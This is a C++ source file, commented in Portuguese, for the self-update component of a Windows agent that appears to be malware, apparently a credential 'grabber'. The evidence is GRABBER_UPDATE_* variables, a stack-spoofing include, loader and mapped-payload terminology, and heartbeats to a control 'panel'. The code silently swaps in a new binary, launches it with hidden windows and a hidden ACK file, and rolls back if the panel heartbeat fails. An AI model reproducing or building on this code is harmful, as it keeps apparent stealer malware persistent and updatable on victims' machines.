// language: C++, file: self_update.cpp
// Aplicador de update A/B.
//
// Sequencia:
//   1. pai baixa o novo exe e chama self_update_launch
//   2. launch sobe este modo destacado e encerra o agente
//   3. este processo espera o pai morrer, copia o atual para .old, move o novo
//      para o lugar e inicia o novo
//   4. espera o arquivo de ACK (escrito pelo agente a cada heartbeat bom)
//   5. ACK = sucesso (apaga .old). Sem ACK em 90 s = mata o novo, restaura o
//      binario anterior e inicia ele.
//
// Por que nao um .bat: um script nao espera, nao verifica heartbeat e nao
// reverte. O binario antigo em memoria e o unico que sobrevive a troca do
// arquivo - ele e o aplicador natural.

#include "self_update.h"

#include "agent_naming.h"

#include <windows.h>
#include <tlhelp32.h>

#include <cstring>
#include <iterator>
#include <string>
#include <vector>

#ifdef AGENT_DLL
#include "stack_spoof_api.h"
#endif

namespace {

std::wstring env_value(const wchar_t* name) {
    wchar_t buffer[1024] = {};
    const DWORD copied = GetEnvironmentVariableW(name, buffer,
                                                static_cast<DWORD>(std::size(buffer)));
    if (copied == 0 || copied >= std::size(buffer)) return std::wstring();
    return std::wstring(buffer, copied);
}

std::wstring ack_path() {
    const std::wstring from_env = env_value(L"GRABBER_UPDATE_ACK");
    if (!from_env.empty()) return from_env;
    return naming::state_dir() + L"\\hb.ack";
}

// Espera o arquivo liberar (o agente antigo ainda pode estar saindo).
bool move_into_place(const std::wstring& from, const std::wstring& to,
                     DWORD timeout_ms) {
    const ULONGLONG limit = GetTickCount64() + timeout_ms;
    for (;;) {
        if (MoveFileExW(from.c_str(), to.c_str(),
                        MOVEFILE_REPLACE_EXISTING | MOVEFILE_COPY_ALLOWED)) {
            return true;
        }
        if (GetTickCount64() > limit) return false;
        Sleep(400);
    }
}

// O aplicador pode continuar rodando a partir do backup renomeado e outros
// loaders tambem. Nesse caso DeleteFile falha; agenda a limpeza para o reboot.
void discard_backup(const std::wstring& path) {
    if (DeleteFileW(path.c_str())) return;
    MoveFileExW(path.c_str(), nullptr, MOVEFILE_DELAY_UNTIL_REBOOT);
}

bool start_process(const std::wstring& path, HANDLE* process_out = nullptr) {
    STARTUPINFOW startup = {};
    startup.cb = sizeof(startup);
    startup.dwFlags = STARTF_USESHOWWINDOW;
    startup.wShowWindow = SW_HIDE;
    PROCESS_INFORMATION info = {};
    std::wstring command = L"\"" + path + L"\"";
    const BOOL started = CreateProcessW(
        path.c_str(), command.data(), nullptr, nullptr, FALSE,
        CREATE_NO_WINDOW, nullptr, nullptr, &startup, &info);
    if (!started) return false;
    if (process_out) {
        *process_out = info.hProcess;
    } else {
        CloseHandle(info.hProcess);
    }
    CloseHandle(info.hThread);
    return true;
}

}  // namespace

void self_update_ack_touch() {
    static ULONGLONG last = 0;
    const ULONGLONG now = GetTickCount64();
    if (last != 0 && now - last < 10'000) return;   // no maximo 1 escrita/10 s
    last = now;
    const std::wstring path = ack_path();
    HANDLE file = CreateFileW(path.c_str(), GENERIC_WRITE, 0, nullptr,
                              OPEN_ALWAYS, FILE_ATTRIBUTE_HIDDEN, nullptr);
    if (file == INVALID_HANDLE_VALUE) return;
    DWORD wrote = 0;
    WriteFile(file, "1", 1, &wrote, nullptr);
    CloseHandle(file);
}

bool self_update_launch(const std::wstring& staged_path) {
    std::vector<wchar_t> buffer(MAX_PATH);
    std::wstring target;
    for (;;) {
        const DWORD copied = GetModuleFileNameW(
            nullptr, buffer.data(), static_cast<DWORD>(buffer.size()));
        if (copied == 0) break;
        if (copied < buffer.size()) {
            target.assign(buffer.data(), copied);
            break;
        }
        buffer.resize(buffer.size() * 2);
    }
    if (target.empty() || staged_path.empty()) return false;

    const std::wstring ack = naming::state_dir() + L"\\hb.ack";
    DeleteFileW(ack.c_str());

    // Passa pelo ambiente: o filho herda, e o mesmo codigo funciona tanto no
    // loader (bootstrap) quanto no agente (payload mapeado).
    SetEnvironmentVariableW(L"GRABBER_UPDATE_TARGET", target.c_str());
    SetEnvironmentVariableW(L"GRABBER_UPDATE_NEXT", staged_path.c_str());
    SetEnvironmentVariableW(L"GRABBER_UPDATE_ACK", ack.c_str());

    // Aplicador destacado: mesmo executavel, outro modo.
    STARTUPINFOW startup = {};
    startup.cb = sizeof(startup);
    startup.dwFlags = STARTF_USESHOWWINDOW;
    startup.wShowWindow = SW_HIDE;
    PROCESS_INFORMATION info = {};
    std::wstring command = L"\"" + target + L"\" --apply-update";
    const BOOL started = CreateProcessW(
        target.c_str(), command.data(), nullptr, nullptr, FALSE,
        CREATE_NO_WINDOW, nullptr, nullptr, &startup, &info);
    if (!started) return false;
    CloseHandle(info.hThread);
    CloseHandle(info.hProcess);
    Sleep(250);
    ExitProcess(0);
}

bool self_update_apply_mode() {
    const std::wstring target = env_value(L"GRABBER_UPDATE_TARGET");
    const std::wstring next = env_value(L"GRABBER_UPDATE_NEXT");
    const std::wstring ack = ack_path();
    if (target.empty() || next.empty()) return false;
    // Build nova ausente: falha imediata, sem backup e sem espera de 60 s.
    // O pai ja saiu; religa o loader antigo para o agente nao ficar fora do ar.
    if (GetFileAttributesW(next.c_str()) == INVALID_FILE_ATTRIBUTES) {
        start_process(target);
        return false;
    }

    // O pai pode ainda estar em ExitProcess; espera o arquivo liberar.
    Sleep(1200);

    // O Windows permite RENOMEAR um exe em execucao, mas nao sobrescreve-lo.
    // O aplicador e o proprio loader alvo; tirar o alvo do caminho primeiro
    // libera o nome para o binario novo. Nome unico evita conflito com um
    // backup antigo que ainda esteja mapeado por outro loader.
    const std::wstring backup = target + L".old." +
        std::to_wstring(GetCurrentProcessId()) + L"." +
        std::to_wstring(GetTickCount64());
    if (!MoveFileExW(target.c_str(), backup.c_str(), 0)) {
        start_process(target);
        return false;
    }

    if (!move_into_place(next, target, 60'000)) {
        move_into_place(backup, target, 60'000);
        start_process(target);
        return false;
    }

    DeleteFileW(ack.c_str());
    HANDLE new_process = nullptr;
    if (!start_process(target, &new_process)) {
        move_into_place(backup, target, 60'000);
        start_process(target);
        return false;
    }

    // 90 s para o agente novo provar que fala com o painel (ACK escrito no
    // heartbeat bom). O ACK foi apagado antes de iniciar: se existe, e novo.
    bool confirmed = false;
    for (int i = 0; i < 90; ++i) {
        Sleep(1000);
        if (GetFileAttributesW(ack.c_str()) != INVALID_FILE_ATTRIBUTES) {
            confirmed = true;
            break;
        }
    }

    if (confirmed) {
        if (new_process) CloseHandle(new_process);
        discard_backup(backup);
        return true;
    }

    // Reversao: mata so o processo novo criado por este aplicador. O loader de
    // outra sessao (ex.: SYSTEM enquanto o update veio do usuario) nao pode ser
    // derrubado: ele continua rodando a versao antiga a partir do backup.
    if (new_process) {
        if (WaitForSingleObject(new_process, 0) == WAIT_TIMEOUT) {
            TerminateProcess(new_process, 0);
            WaitForSingleObject(new_process, 5000);
        }
        CloseHandle(new_process);
    }
    Sleep(800);
    if (!move_into_place(backup, target, 60'000)) {
        start_process(backup);
        return false;
    }
    return start_process(target);
}

